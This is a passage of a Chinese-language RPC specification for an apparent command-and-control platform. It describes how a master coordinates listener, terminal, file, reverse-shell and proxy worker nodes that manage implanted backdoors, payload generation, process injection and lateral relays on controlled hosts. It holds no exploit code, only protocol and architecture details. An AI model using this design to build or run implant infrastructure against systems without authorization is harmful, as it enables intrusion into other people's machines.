# 玄同 worker RPC 通讯规范（契约版本 v1.0）

> **本文件是分发副本。** 事实来源是平台主仓的 `docs/rpc-spec.md`；副本可能滞后，
> 两边不一致时以主仓为准。
>
> 本文件里的相对路径按 **SDK 模块根目录**书写：`proto/`、`workersdk/`、`rpc/`、
> `rpcclient/`、`routes/`、`sysinfo/`、`util/`、`safedog/`、`beaconcrypto/` 都是
> SDK 自带的包；仍写作 `pkg/...` 的则是平台主仓内部的包，不在本目录里。
>
> 机读契约以 `proto/*.proto` 为准，本文是语义说明。两者不一致时以 proto 为准并修订本文。
>
> 本文描述的是 **master ↔ worker 之间的进程间 RPC**：master 是**协调方**（只做编排与状态展示，
> 不持有任何数据面密钥材料），worker 是**能力提供方**（各自自治，按需被 master 拨号调用）。

## 0. 文档定位与版本口径

### 0.1 本文覆盖的三层协议

平台里同时存在三种「master 之外」的通信，它们的边界必须分清：

| 层 | 谁和谁通信 | 载体 | 本文位置 |
|---|---|---|---|
| **RPC 契约层** | master → worker | 进程间 gRPC（明文，单令牌） | §1–§5（本文主体） |
| 数据面层 | 浏览器 / 被控端 / 外部客户端 ↔ worker | HTTP / WebSocket / 裸 TCP | §6（**不是 RPC 面**，是 RPC 编排的下游） |
| 控制面层 | 监听器 ↔ 后门 | 由实现者自定（内置走 HTTP） | §7（**不是 RPC 面**，协议中立） |

三条边界：

- **RPC 面只有一条**：master 用 gRPC 调 worker，鉴权是节点自己的 16 位接入密钥。
- **数据面的字节流不经 master**：RPC 只负责**铸发一次性凭据**并把地址与凭据写进任务内容，
  真正的字节流由两端直连。
- **控制面不在契约内**：master 不约束、不依赖、也不推断监听器与后门怎么通信。
  监听器实现者自定传输、加密与握手。

### 0.2 版本模型：五条互不相干的版本轴

版本号在这套系统里出现在五个位置，各管各的，**不可混谈**：

| 版本轴 | 当前取值 | 载体 | 变更含义 |
|---|---|---|---|
| **产品发布版本** | **1.0.0** | `pkg/version`、`VERSION`、`web-client/package.json`、交付包 | master/五类内置 worker/SDK/控制台统一的产品版本；与控制台 `/api/v1/version` 一致 |
| **契约版本** | **v1.0**（SDK 侧标识 `xt-worker-contract/v1`） | 本文 + `spec/` | RPC 契约的**主版本**：服务名、方法集、字段语义、鉴权位置、错误语义 |
| **节点规范标识** | `http/v1` · `pty/v1` · `file/v1` · `nc/v1` · `proxy/v1`（第三方监听器自声明，如 `tcp/v1`） | `WorkerStatus.spec` | 单个节点实现遵循到哪一步。**新增可选方法不升标识** |
| 能力清单版本 | `xt-caps/v1` | `WorkerStatus.capability_json` | AI 可读能力清单的文档版本 |
| 生成菜单版本 | `builder-menu/v1` | `BuilderMenu.menu_version` | 生成参数菜单的文档版本 |

要点：

- **契约版本 v1.0** 管的是「master 与 worker 的接口面」。破坏性变更（删方法、改字段语义、
  改令牌位置、改任务内容格式）才提升主版本并走 OpenSpec 变更流程；新增可选方法与
  additive 字段不动主版本。
- **规范标识与契约版本各自独立演进**：标识里的版本位只表达「这一类别节点实现遵循到
  哪一步」，与契约版本无关。文件节点只有 `file/v1` 一个规范——临时上传凭证、凭据本这些
  后续能力都以**可选方法**加入，不占用标识版本位；能力有无由节点自述的 `features` 与
  `capability_json` 判定（见 §1.2 与 §3.4）。
- **SDK 侧的 `xt-worker-contract/v1` 与本文的 v1.0 是同一主版本的两种写法**：SDK 需要一个
  稳定的字符串标识放在清单与合规检查里（`conformance/contract.go` 的 `ContractVersion`），
  本文用人读的 `v1.0`。

### 0.3 与其它文档的关系

| 文档 | 关系 |
|---|---|
| `proto/*.proto` | **线上格式的事实来源**。服务、方法、消息、字段以 proto 为准；本文解释语义，不重复定义字段号 |
| `spec/` | 面向第三方开发者的**收敛版义务**：总则、五套服务逐方法规范、插件加载、载荷生成、合规检查。与本文冲突时以 proto 与 `spec/` 的强制要求为准 |
| `spec/rpc-manifest.json` | 从 proto 生成的机读方法表（**5 套服务 / 63 个方法 / 24 个可选方法**），`conformance` 与 `workercheck` 直接消费它 |
| `docs/rpc-spec.md` | **本文的分发副本**（随 SDK 单独交付）。事实来源是本文，副本可能滞后 |
| `openspec/specs/rpc-contract/` | RPC 契约的**行为基线**（事实来源）。本文是同一件事的通讯规范视角 |
| `openspec/specs/beacon-protocol/`、`http-beacon-profile/` | §7 那部分（控制面层）的行为基线 |
| `docs/mcp-tools.md` | MCP 工具面与控制台路由的映射 |
| `spec/beacon-development.md` | beacon（植入体）作者视角的收敛规范（任务目录、caps 注册表、数据面对接、护栏）；事实来源仍是本文与 `proto/` |
| `docs/deployment.md`（平台主仓，不随 SDK 分发） | 部署形态、端口暴露、升级步骤与运维排障 |

## 1. 架构与 master 协调模型

### 1.1 调用方向

```
        master      ────────────────────────────────────▶  worker
                （添加节点时探测 GetStatus；业务调用按需拨号，用完即关；
                  带该节点自己的 16 位接入密钥）

http_bind_worker    ────────────────────────────────────▶  fileworker
                （编译产物推送：凭 master 申请的一次性推送凭据走数据面，
                  地址与凭据由 master 在请求中下发）

        被控端      ────────────────────────────────────▶  fileworker
                （凭一次性 token 直连数据面收发文件，不经 master）

        浏览器      ────────────────────────────────────▶  fileworker
                （凭临时访问凭证直连操作员面收发文件，不经 master）

        浏览器      ────────────────────────────────────▶  nc_worker
                （凭一次性操作员凭证直连终端数据面，不经 master）

        后门        ────────────────────────────────────▶  proxy_worker
                （凭 0xB5 的 16 位转发 key 建立控制隧道；固定目标由后门拨号，
                  SOCKS5 动态目标由控制帧逐连接下发；transport=lateral 时
                  控制/数据 WebSocket 跑在横向链路 OPEN(connect) 字节流上）

        外部客户端  ────────────────────────────────────▶  proxy_worker
                （访问代理节点监听端口：固定转发=裸 TCP + 源 IP 票据；
                  SOCKS5 转发=RFC 1928 认证 + CONNECT）

        代理节点 A  ────────────────────────────────────▶  代理节点 B
                （互联通道：A 的 exit_mode=upstream 转发以上游 B 的 SOCKS5
                  出口拨目标；B 自身也可以再指向 C，形成多级接力）
```

### 1.2 五类节点

worker 按 RPC 规范分类。台账里存的是**类别标识**（`kind`），**协议身份由规范标识承载**
（`spec`）——监听器类别内可并存多种协议实现。

| 类别 `kind` | 规范标识 `spec` | 服务 | 职责 |
|---|---|---|---|
| `listener` | 节点自声明（内置 `http/v1`，第三方可 `tcp/v1` 等） | `ListenerWorkerService` | 主机台账、指令下发、结果取回、载荷生成（可选）、节点控制台（可选）、主机后门指令（可选） |
| `pty` | `pty/v1` | `PtyWorkerService` | 超级终端会话中继（浏览器与被控端各自直连本节点） |
| `file` | `file/v1` | `FileWorkerService` | 七桶对象存储、元数据、三类直传凭据的签发、平台级凭据本 |
| `nc` | `nc/v1` | `NcWorkerService` | 多端口裸 TCP 反弹接管、主机历史、操作员终端 |
| `proxy` | `proxy/v1` | `ProxyWorkerService` | 固定目标 / SOCKS5 动态目标转发、端口探测、代理节点互联通道与 AES 数据隧道 |

- **master**（服务中心）：唯一持有内置会话存储（登录令牌）与用户库；**不监听进程间 gRPC**
  （`MasterService` 已下线）；持久化 worker 台账（节点由操作员在前端按 IP、端口与 16 位
  接入密钥添加时写入）。
- **worker**：启动后**不注册**、无周期心跳；不依赖 master 存活即可工作（后门心跳热路径零 RPC）。

> **`MasterService` 已下线**（master 实现、worker 调用）：它只承载节点注册（早已废弃）
> 与「自定义 worker 远程校验操作员令牌」两个方法，而后者需要一份部署级共享凭据
> 才能有资格调用 master，与「全局只有节点接入密钥」的目标冲突。内置五类 worker
> 本就不调用它。`proto/master.proto` 与 `rpcclient/master.go` 一并删除，
> master 不再监听进程间 gRPC 端口。

补充两点标识口径：

- **文件节点只有一个规范标识 `file/v1`**：七桶对象存储、元数据、三类直传凭据与平台级
  凭据本都在同一套 `FileWorkerService` 里。后加的三组方法（临时上传凭证、凭据本）都是
  **可选方法**——未实现的节点回 `UNIMPLEMENTED`，master 按自述能力清单判定并对操作员与
  MCP 隐藏相关入口（fail-closed），因此新增能力既不升规范标识，也不要求既有节点升级。
  能力差异由 `meta_json.features`（`cred_handshake_v1` / `fs_proto_v2` / `cred_store_v1`）与
  `capability_json` 承载。
- **监听器节点的协议身份由节点自述**：内置实现为 `http/v1`（HTTP 传输的 bind worker——
  http 监视器、主机/任务/结果自治、后门编译）；第三方可自声明任意协议标识
  （如 `tcp/v1`、`dns/v1`），同一类别下并存，靠规范标识区分。

### 1.3 master 的六个协调动作

master 对 worker 的全部能力，归纳为六件事。实现见 `internal/master/registry`。

| # | 动作 | 机制 | 说明 |
|---|---|---|---|
| 1 | **建台账** | 操作员在前端添加节点 | master 现场拨号 `GetStatus` 发现类别与公开端点后 upsert 落库；接入密钥以 `AES(secure_key)` 密文存 `key_cipher` |
| 2 | **探活** | `GetStatus`（五套服务同名方法） | 按需拨号，**不是**周期心跳。成功时刷新台账的 `version` / `spec` / `meta_json` / `detail_json` / `capability_json` |
| 3 | **按需拨号** | `Call<Kind>` / `Call<Kind>Optional` | 每次业务调用现场建连、用完即关，**不缓存连接**；失败按 §3.2 分类回写台账 |
| 4 | **主机归属解析** | `Locate(host_id)` | 维护 `host_id → 监听器节点名` 映射；未命中时现场扫描各监听器节点。命令中转靠它找到该发给谁 |
| 5 | **能力探测** | `capability_json`（自述）+ `features`（行为特征）+ 可选方法 | 决定「这次能不能下发」「工具面显不显示」，**不参与路由** |
| 6 | **失败分类** | `isNodeFault(err)` | 区分「通信失败」（写离线原因）与「节点已应答」（只刷最后成功时间） |

要点：

- **能力探测不参与调度路由**：能力清单只用于组装 MCP 工具目录与展示，以及判断某个动作
  该不该下发；master 不会因为节点能力不同而改变调用路径。
- **可选能力探测不污染节点离线原因**：可选方法回 `UNIMPLEMENTED` 时，master 既不写
  台账离线原因，也不改变节点在线状态（见 §3.4）。
- **台账里的 `spec` 与 `capability_json` 只在探活/添加时刷新**：节点升级后要点一次
  「探活」，否则新能力不会出现在工具面（fail-closed）。

### 1.4 worker 自治边界

- 主机注册表、任务队列、执行结果全在节点本地。master 只在用户交互时经 RPC 中转命令、
  代取结果，平时不保持连接。
- 常规任务内容（`type` + `content`）由 master 拼好；`HostExec` 路径由监听器节点的
  指令注册表生成（见 §5.1「主机后门指令」）。无论来源，节点只负责排队，等后门
  取走时下发（取任务热路径零 RPC）。
- 节点自述的公开端点（`meta_json`）由 master 透出给前端展示，不做逻辑判断。

## 2. 传输与鉴权

### 2.1 令牌模型

- 传输：**明文 gRPC**，不做加密，也没有进程间证书与 CA。
- 鉴权：metadata `authorization: Bearer <token>`。
- worker 的 gRPC 服务端**只认一个令牌**：自身 `access_key`（16 位，`key.txt` 内容）。
  **没有部署级共享令牌**，也没有对等调用专用的第二把令牌。
- **令牌就是节点身份**：它每次调用都在明文里出现，处在链路中间的被动嗅探者捡到一次
  流量即得该节点的完全控制权。
- **fail-closed**：服务端持有的令牌为空时拒绝**全部**调用（返回 `codes.Unauthenticated`），
  不存在「不校验」的模式。进程一旦因配置缺失拿不到令牌，宁可拒绝服务也不裸奔。

| 调用 | 服务端接受的令牌 |
|---|---|
| master → worker | 该 worker 的 `access_key`（key.txt 内容，操作员添加节点时录入，master 侧 AES(secure_key) 密文落库） |
| 监听器节点 → 文件节点（推产物） | 文件节点铸造的一次性推送凭据（见 §6.5），**不是**文件节点的接入密钥 |

**不在本规范内**：操作员令牌（控制台 → master）——master 用内置会话存储自校验；文件字节流的
操作员访问改走 §6.6 的临时凭证（身份由 master 在 `GrantOperatorAccess` 里背书），
`ValidateToken` 保留给其他自定义 worker 的操作员 HTTP 接口使用。

### 2.2 明文传输的边界

进程间 gRPC **不做加密**，这是本版本的显式取舍：

- **没有进程间证书**：五类 worker 不生成 `cert_dir` 下的证书，master 也不监听进程间 gRPC
  （`MasterService` 已下线，见 §1.2）。控制台对浏览器的 TLS（`ssl.enabled`）与后门控制面
  profile TLS 属另外两条链路，不受影响。
- **没有部署级共享令牌**：不存在需要六份配置逐字节对齐的秘密。各节点只认自己的 16 位
  接入密钥。
- **代价**：16 位接入密钥以明文 Bearer 形式过网，抓到一次 gRPC 流量即得该节点的完全
  控制权。因此：
  - 容器编排默认把 gRPC 管理端口（7910 / 7920 / 7930 / 7940 / 7950）只绑宿主机回环；
  - 跨机部署必须走内网 / VPN / SSH 隧道，不得把管理端口直接暴露到公网；
  - 操作员直连 worker 的自定义客户端同样受此约束（令牌过网明文）。

### 2.3 部署面

- **节点准入**：master 添加节点时录入该 worker 的 16 位 `access_key`，此后每次拨号都用它
  鉴权；密钥不对时 worker fail-closed 拒绝，节点表现为离线、`last_error` 记录失败原因。
- **worker 启动不注册**：五类 worker 启动后均不产生指向 master 的注册或周期 RPC；节点由
  操作员在 master 前端按 IP、端口与终端输出的 16 位接入密钥添加。master 添加时按
  **监听器 → PTY → File → NC → Proxy** 顺序拨号 `GetStatus`，用录入密钥完成鉴权，
  以实际应答的服务确定节点类别；密钥错误或节点不可达时拒绝添加且不写台账。
- **端口暴露**：容器编排下 gRPC 管理端口默认只绑宿主机回环 `127.0.0.1`，不对外发布——
  这些端口上的令牌随每次调用在隧道内明文出现，对外暴露等于把令牌摊开。master 与 worker
  在同一 compose 网络内走服务名直连（如 `http_bind_worker:7910`），不受宿主机端口绑定影响；
  需要跨机直连某个 worker 的 gRPC 服务时，在 `build/docker/docker-compose.yml` 里把对应
  端口改成 `PORT:PORT` 并用防火墙限制来源。

### 2.4 直连调用模型

操作员客户端也可持某节点的 `access_key`（key.txt），按与 master **完全相同**的调用模型
（`authorization: Bearer <access_key>`、按需拨号用完即关）直连对应 worker 服务（如
`ListenerWorkerService`），完成主机查询、任务下发、结果查询与目录缓存读取（文件浏览为
「下发 0xA4 → 轮询 `GetFileDir`」两段式）。调用方实现可参照 `rpcclient/call.go`。

旧版 `standalone` / `master_rpc` 配置项与 `--standalone` / `--master` 启动参数已删除：
当前架构下所有 worker 均不注册，旧启动脚本需去掉这两个参数。

## 3. 通用约定

### 3.1 WorkerStatus：节点自述的三份 JSON

`GetStatus` 是五套服务共有的方法，返回 `WorkerStatus`。其中三份 JSON 文本承载了节点自述，
**都是字符串字段**——新节点扩展它们不影响旧 master 的解析。

#### 3.1.1 `meta_json`：公开端点与行为特征

添加节点时由 master 从各服务的 `GetStatus` 读取，写入 `workersdk/meta.go` 里同名结构：

```jsonc
// 监听器节点（类别 kind=listener）——家族级字段 + 协议专属字段
//
// 家族级：public_addr（对外可见地址）与 features（行为特征）是 master 真正解析的；
// 协议专属信息由节点自行组织，master 只透出展示、不解析其内容做逻辑判断。
{"public_addr": "1.2.3.4:27001",   // 后门回连地址（写入后门编译配置）
 "protocol": "http/v1",             // 协议标识（规范标识），同类别下区分不同协议实现
 "features": ["builder_v1"],        // 节点自述的行为特征（未声明即 fail-closed）
 // 内置 HTTP 实现额外上报协议专属信息：
 "routes": ["/k3m9x2qv/<uuid>", "...6 条"]}
// 第三方实现可把协议专属信息放在 extra 段：
{"public_addr": "1.2.3.4:4444", "protocol": "tcp/v1",
 "extra": {"port": 4444, "domains": ["a.example.com"]}}
// pty/v1
{"public_addr": "1.2.3.4:27004",   // 终端数据面对外地址（浏览器与被控端拨号用）
 "route_path": "/w7n4t2ab/<uuid>"} // 终端端点随机路由（两段拼成 ws://<addr><route_path>）
// nc/v1
{"public_addr": "1.2.3.4:27005",   // 操作员终端数据面对外地址（浏览器拨号用）
 "route_path": "/r5q8m3xz/<uuid>", // 终端端点随机路由（两段拼成 ws://<addr><route_path>）
 "shell_ports": [4444, 5555]}      // 部署配置的裸 TCP 反弹监听端口
// file/v1
{"api_addr": "10.0.0.5:27002",         // 操作员面内网地址（探活/预留）
 "public_addr_api": "1.2.3.4:27002",   // 浏览器直连地址（GrantOperatorAccess 回带给前端；
                                      // 回带时补成 http:// 绝对 URL，浏览器才能直接用）
 "public_addr_beacon": "1.2.3.4:27003", // 被控端直连数据面地址（写进任务内容）
 "routes": ["/b9v2k6pd/<uuid>", "...7 条"],  // 数据面路由（写进后门 RAPI）；
                                            // 下标 5 为 stage 分段拉取，旧后门不使用
 "curl_route": "q7r2m5xk",                 // 临时上传端点的路径随机段（见 §6.8）
 "curl_key_limit": 50,                     // 同时存活的临时上传凭证上限（超出淘汰最早的一把）
 "curl_key_ttl_seconds": 600,              // 临时上传凭证的缺省有效期
 "curl_max_bytes": 67108864}               // 单次 curl 上传的体积上限（64 MiB）
// proxy/v1
{"public_addr": "1.2.3.4:27006",           // 控制/数据 WebSocket 数据面对外地址
 "route_path": "/p7m2k9xd/<uuid>",         // 隧道端点的随机路径（与 public_addr 拼成完整地址）
 "forward_bind": "0.0.0.0",                // 转发监听绑定地址（ProbePort 也在这上面试绑）
 "forward_public_host": "1.2.3.4",         // 操作员访问转发端口时使用的对外主机
 "port_min": 20000,                        // 允许创建的监听端口区间下限
 "port_max": 60000,                        // 允许创建的监听端口区间上限
 "features": ["proxy_stream_key_v1",       // per-stream 密钥下发（必需特征）
              "socks5_v1",                 // 可选：SOCKS5 动态目标转发
              "upstream_v1",               // 可选：代理节点互联通道
              "port_probe_v1"]}            // 可选：端口探测
```

> `curl_route` 是**独立于 `routes[]`** 的随机路径段：它不出现在任何后门二进制里，
> 也不占用 RAPI 的任何一个下标（`routes[]` 仍是 7 条，与后门的硬契约不变）。

> 路由前缀在 worker 首次生成配置时随机产生（如上面的 `k3m9x2qv`），不承载业务语义，
> 也不得使用 `http` / `pty` / `nc` / `c2` 等固定词。配置中已有的前缀与整批路由在重启后
> 原样复用；`--init` 只补齐缺失字段，不会重置存量路由。

> 控制面 v2 / profile 变更**不修改** `ListenerWorkerService` 的方法与消息字段：
> `meta_json` 是字符串，`profile` 摘要按 JSON additive 扩展，旧 master 忽略该键即可。

`features` 是节点自述的**行为特征**，与 `capability_json`（业务操作清单）语义不同：

| 特征 | 含义 | 用途 |
|---|---|---|
| `builder_v1` | 具备载荷编译能力 | 后门生成器页的「编译」徽标（**只是提前提示**，生成菜单才是权威探测） |
| `console_v1` | 实现了节点控制台 | 前端提示徽标，不是入口硬门槛 |
| `cred_handshake_v1` | 文件面支持凭据握手与一次性会话密钥 | 编排文件类任务前的 fail-closed 前置校验 |
| `fs_proto_v2` | 文件面支持协议 v2（统一帧 + 认证加密） | 文件面协议破坏性切换的 fail-closed 前置校验 |
| `dp_key_v1` | 终端节点支持会话密钥模式 | 编排 0xB3 终端会话前的前置校验 |
| `proxy_stream_key_v1` | 代理节点支持 per-stream 密钥下发 | 编排 0xB5 转发前的前置校验 |
| `socks5_v1` | 代理节点支持 SOCKS5 动态目标转发（RFC 1928 CONNECT） | 创建 `mode=socks5` 转发前的 fail-closed 前置校验 |
| `upstream_v1` | 代理节点支持互联通道与本机/上游出口（`exit_mode=worker` / `upstream`） | `exit_mode=worker/upstream` 与互联通道编排前的 fail-closed 前置校验 |
| `port_probe_v1` | 代理节点支持端口探测（`ProbePort`） | 「新建转发」弹窗的端口推荐/占用校验入口；未声明时降级为操作员手填端口 |
| `lateral_relay_v1` | 监听器实现了横向中继（`OPEN(connect)` 白名单代拨 / `OPEN(relay)` 多级），`lateral.relay.enabled=true` 时声明 | relay 相关编排的前置提示；**不声明**时 master 不承诺经该节点中继可用 |

`builder_v1` 由节点在 `GetStatus` 时**现算**（Go 工具链可用且后门模板树存在），运行期补装
工具链后探活一次即刷新声明。master MUST NOT 因节点未声明 `builder_v1` 而阻断生成调用。
MUST NOT 混入 `capability_json`——前者是「节点支持哪些运维动作」，后者是「节点支持哪些
业务操作」，混在一起会让 master 误判能力边界。

> **节点 features 与主机 caps 是两个命名空间，别混用**：`features` 是**节点**自述的运维
> 能力；`HostInfoMsg.caps` 是**后门**自述的任务能力（`proc_inject_v1`、`proc_clone_v1`、
> `proc_list_v2`、`proc_kill_v1`、`linux_memfd_v1`、`dp_key_v1`、`file_cred_v1`、
> `file_proto_v2`、`proxy_stream_key_v1`、`data_cipher_v3` 等）。编排文件类任务时两侧
> 都要看：主机 `caps` 含 `file_cred_v1` **且** `file_proto_v2`（后门支持凭据握手与
> 文件面协议 v2）**且**目标文件节点 `features` 含 `cred_handshake_v1` **且**
> `fs_proto_v2`，任一不满足即 fail-closed 拦截。

#### 3.1.2 `detail_json`：随状态上报的展示用 JSON

不参与调度与路由，属非破坏性扩展（`common.proto` 已有该字段，无需新增字段）：

```jsonc
// 监听器节点、pty/v1、nc/v1
{"system": {"available": true, "os": "Ubuntu 22.04", "arch": "amd64",
            "cpu_cores": 8, "threads": 16, "mem_total": 32768, "mem_used": 12288,
            "load1": 1.2, "disk_used": 120.5, "disk_total": 512, "uptime_seconds": 86400}}
// file/v1：在 system 之外保留七个分区的对象数与字节数
{"buckets": [{"bucket": "sync", "count": 3, "bytes": 1048576}, "..."],
 "system": { /* 同上 */ }}
// 监听器节点：有过握手被拒时额外带最近 10 条（新的在前；无则不出现该键）
// 字段：time / reason / ip / beacon(前 12 位) / skew_seconds(仅时间戳越界) / detail
{"system": { /* 同上 */ },
 "handshake_rejects": [
   {"time": 1795836059, "reason": "stale handshake", "ip": "192.168.178.1",
    "beacon": "f00072be113c", "skew_seconds": 601,
    "detail": "时间戳越界：目标机比监听器慢 601 秒（允许 ±300 秒），请先校正目标机时间"}]}
```

`handshake_rejects` 是排障字段：握手失败的后门不会留下主机记录，目标机时钟漂移
（时间戳越界）、载荷证明不符、绑定冲突这类「节点在线但主机不上线」的问题只能从这里
看出来。节点内存中保留最近 20 条、上报 10 条；记录不含握手材料、会话密钥或任何密文。

master 在添加节点与按需探活成功时把最近一次 `detail_json` 写入台账并发给前端；
非 Linux 平台 `system.available=false`，控制台据此显示不可用而不是伪造数值。

#### 3.1.3 `capability_json`：AI 可读能力清单

字段 10（additive），格式为 `xt-caps/v1`，由 `workersdk.ValidateCapabilityManifest` 校验：

```jsonc
{"schema": "xt-caps/v1",
 "worker": {"kind": "listener", "spec": "http/v1"},
 "operations": [
   {"id": "host.cmd", "title": "在受控主机执行命令",
    "description": "向指定在线主机下发命令任务……",
    "category": "主机管理", "risk": "normal",   // safe / normal / dangerous
    "params": {"type": "object",
               "properties": {"host_id": {"type": "string", "description": "主机标识"},
                              "command": {"type": "string", "description": "命令串"}},
               "required": ["host_id", "command"]}}
 ]}
```

- 五个内置 worker 在 `GetStatus` 中填充该字段（内容来自 `workersdk/capability.go`
  的编译期常量）；旧 worker 返回空串，master 回落同类型的内置缺省清单。
- SDK 的五个包从**实际实现的方法集**生成清单：内置清单里依赖未实现可选接口的
  操作会被裁掉（文件节点未实现 `CurlUploadGranter` 时不声明 `file.curlkey.*`；监听器未实现
  `Builder` 时不声明 `implant.menu` / `implant.generate`，未实现 `ConsoleProvider` /
  `HostCommandProvider` / `LateralProvider` 时同样裁掉对应操作）。
- 第三方监听器使用 SDK 且不提供 `Options.Capability` 时，缺省清单只含 `Service` 接口保证的
  核心操作与已实现可选接口对应的操作；`host.inject`、`host.clone`、`host.proc.kill`、
  `host.terminal.*`、`proxy.forward.create`、`host.file.*`、`plugin.load` 等依赖具体后门或
  其它数据面节点的操作**默认不声明**，必须由实现者显式提供完整清单。显式声明了未实现可选
  接口对应的操作会让 SDK 启动失败，避免把「工具可见但调用必回 UNIMPLEMENTED」的节点放进工具目录。
- 五类内置清单都声明了本类型的业务操作（pty/nc/proxy 不再是空清单）；跨类型操作
  （如 `host.terminal.open`、`plugin.load`、`proxy.forward.create`）在涉及的所有类型清单中
  以相同参数集合声明，供 master 的 `RequiredKinds` 逐类型判定。
- 参数类型支持 `string`/`integer`/`number`/`boolean`/`array`，以及 `object`（自由结构提示，
  不做递归校验；用于 BOF 参数这类由插件 manifest 决定形状的输入）。
- 清单只用于 master 组装 MCP 工具目录与展示，**不参与调度与路由**；master 校验失败只记
  系统日志并回落，不拒绝节点。
- **节点自述优先**：节点有合法自述 → 以自述为准，其未声明的操作视为不支持；节点没有
  合法自述（旧节点、清单为空或校验失败）→ 用该类别的内置缺省清单。自述优先而非与内置
  缺省取并集，是因为监听器节点可由第三方实现且协议各异——并集会把内置操作补回自述清单，
  让 MCP 工具面暴露节点实际不支持的操作（尤其是注入、进程克隆这类危险操作）。
- 清单 MUST NOT 包含接入密钥、beacon salt、token 或任何会话凭证；单清单上限 64 个操作、
  64 KiB，操作 id 形如 `host.file.delete`。

### 3.2 业务失败 vs 节点故障

- **业务失败**：请求被节点正常处理但业务上不成立，用 `Ack{ok:false, message}` 表达
  （HTTP 层透出为 `{code, message}`）。业务失败**不是**节点故障。
- **节点故障**：传输失败、鉴权失败、panic 等，用 gRPC 错误码表达——master 捕获后写台账
  `last_error` 并展示离线原因。

master 判定一次调用失败算不算节点故障时，采用**默认已应答**——只有传输层失败
（`UNAVAILABLE` / `DEADLINE_EXCEEDED` / `CANCELED`）、身份校验失败（`UNAUTHENTICATED`）与
非 status 错误（`UNKNOWN`）算通信失败，写回台账 `last_error` 并把节点显示成离线；其余一切
错误码（业务结果、`UNIMPLEMENTED`、`RESOURCE_EXHAUSTED`、`INTERNAL` 等）都是节点对请求作出的
答复，只刷新最后成功时间，**不写失败原因、不改变在线状态**。

> 通信失败集合以**显式枚举**维护——白名单模型每漏一个状态码就是一次静默的误标离线
> （响应超出收包上限与可选方法未实现都曾因此把活着的节点显示成离线）。新的状态码必须
> 默认落在「已应答」一侧。

- **客户端收包上限**：master 与 worker 之间的 gRPC 客户端收包上限与服务端一致
  （16 MiB，见 `rpc` 的 `MaxMessageSize`）。gRPC 客户端的默认收包上限只有 4 MiB，
  不对齐的话大应答（任务日志全量、文件元数据列表）会在客户端侧被判成
  `RESOURCE_EXHAUSTED`。

### 3.3 超时约定

master 侧按调用类别约定超时（实现见 `internal/master/api`）：

| 类别 | 超时 | 覆盖的方法 |
|---|---|---|
| 主机列表 | `master.rpc_timeout_seconds`（缺省 30s） | `ListHostsPaged` / `ListHosts`（含降级路径） |
| 主机详情 / 备注 / 移除 / 目录 / 结果 / 菜单 / 配置 | 8s | `GetHostInfo`、`SetHostRemark`、`RemoveHost`、`GetFileDir`、`GetTaskResults`、`GetBuilderMenu`、`ModConfig`、`ClearTaskResults` |
| 主机详情（能力校验链路） | 12s | `GetHostInfo`（编排文件/终端/代理任务前的能力核对） |
| 主机详情（默认 shell 解析） | 5s | `GetHostInfo`（pty 侧取默认 shell） |
| 命令下发 | 10s | `SendCommand` |
| 探活 | 8s（文件节点采样 5s / 3s） | `GetStatus` |
| 节点控制台 | `master.rpc_timeout_seconds`（缺省 30s） | `ConsoleExec`（节点侧自行限时，上限 25s，见 §5.1） |
| 主机后门指令 | `master.rpc_timeout_seconds`（缺省 30s） | `HostExec`（节点侧自行限时，上限 10s，见 §5.1） |
| 载荷生成 | 10min | `GeneratePayload` |
| 注入 / 克隆的现场生成 | 10min（后台编排） | `GeneratePayload` |
| 文件直传授权 | 8s | `GrantTransfer` |
| 文件元数据 / 操作员直传 | 8s | `ListFileMeta`、`DeleteFileMeta`、`RegisterFileMeta`、`ProcessPlugin`、`GrantOperatorAccess`、`GetPluginMeta` |
| 临时上传凭证 | 8s | `GrantCurlUpload`、`ListCurlUploads`、`RevokeCurlUpload` |
| 终端会话 | 10s | `CreateSession` |
| 终端会话回收 | 8s | `CloseSession` |
| nc 主机列表 / 备注 / 下线 / 删除 | 8s | `ListHosts`、`SetHostRemark`、`CloseHost`、`RemoveHost` |
| nc 操作员会话 / 接入凭据 | 10s | `CreateOperatorSession`、`ReleaseOperatorSession`、`CreateAccessCredential` |
| 代理转发列表 / 备注 / 关闭 | 8s | `ListForwards`、`SetForwardRemark`、`CloseForward` |
| 代理转发创建 / 删除 / 重新下发 / 取客户端凭据 | 10s | `CreateForward`、`RemoveForward`、`GetForwardTask`、`GetClientKey` |
| 代理端口探测 | 8s | `ProbePort`（`port>0` 含一次瞬时试绑；不长期占用端口） |
| 代理目标探测 | `timeout_ms` + 5s 余量（缺省 13s） | `ProbeForwardTarget`（`timeout_ms` 缺省 8000、上限 30000；节点侧另有 1s 下限） |
| 代理互联通道创建 | 20s | `CreateUpstreamLink`（含一次 SOCKS5 握手 + CONNECT 验证；含上游转发创建时全程 30s） |
| 代理互联通道列表 / 删除 | 8s / 10s | `ListUpstreamLinks` / `RemoveUpstreamLink` |
| 流式对象传输 | 不设总超时（按传输实际时长） | `PutObject`、`GetObject` |
| 读文件对象 | 2min | `GetObject`（file 桶） |

补充约定：

- `master.rpc_timeout_seconds`（缺省 30 秒，0 表示取缺省）只接在**主机列表**、
  **节点控制台**与**主机后门指令**三条链路上，其余类别按上表的固定值。
- **超级终端会话不经过 RPC 超时表**：它由 pty_worker 预建会话、浏览器与后门各自直连该
  节点，通道时长由节点侧会话生命周期决定（TTL 默认 10 分钟）。
- **nc 终端同理**：凭证 TTL 只覆盖铸发到挂载的窗口，挂载后的通道时长由 nc_worker 与裸 TCP
  连接的生命周期决定。

### 3.4 可选方法与降级规则

**可选方法**指 proto 中存在、但允许节点返回 `UNIMPLEMENTED` 的方法。当前共 **24 个**：

| 服务 | 可选方法 | 旧节点行为 | master 的降级 |
|---|---|---|---|
| Listener | `ListHostsPaged` | `UNIMPLEMENTED` | 整表列举 + master 侧本地过滤分页（功能不缺失） |
| Listener | `GetBuilderMenu` | `UNIMPLEMENTED` | 构造五段全禁用菜单并提示升级 |
| Listener | `GeneratePayload` | `UNIMPLEMENTED` | 提示「节点未升级或未实现生成能力」 |
| Listener | `ConsoleExec` | `UNIMPLEMENTED` | 提示「节点未升级或未实现控制台」 |
| Listener | `HostExec` | `UNIMPLEMENTED` | 提示「节点未实现主机指令」；不回落 shell、不写离线原因 |
| Listener | `CreateLateralLink` / `RevokeLateralLink` / `ListLateralLinks` / `GetLateralTask` | `UNIMPLEMENTED` | 提示「节点未升级」且不写节点离线原因 |
| File | `GrantCurlUpload` / `ListCurlUploads` / `RevokeCurlUpload` | `UNIMPLEMENTED` | 提示「文件节点版本过低」；能力清单里相关工具**不出现**（fail-closed） |
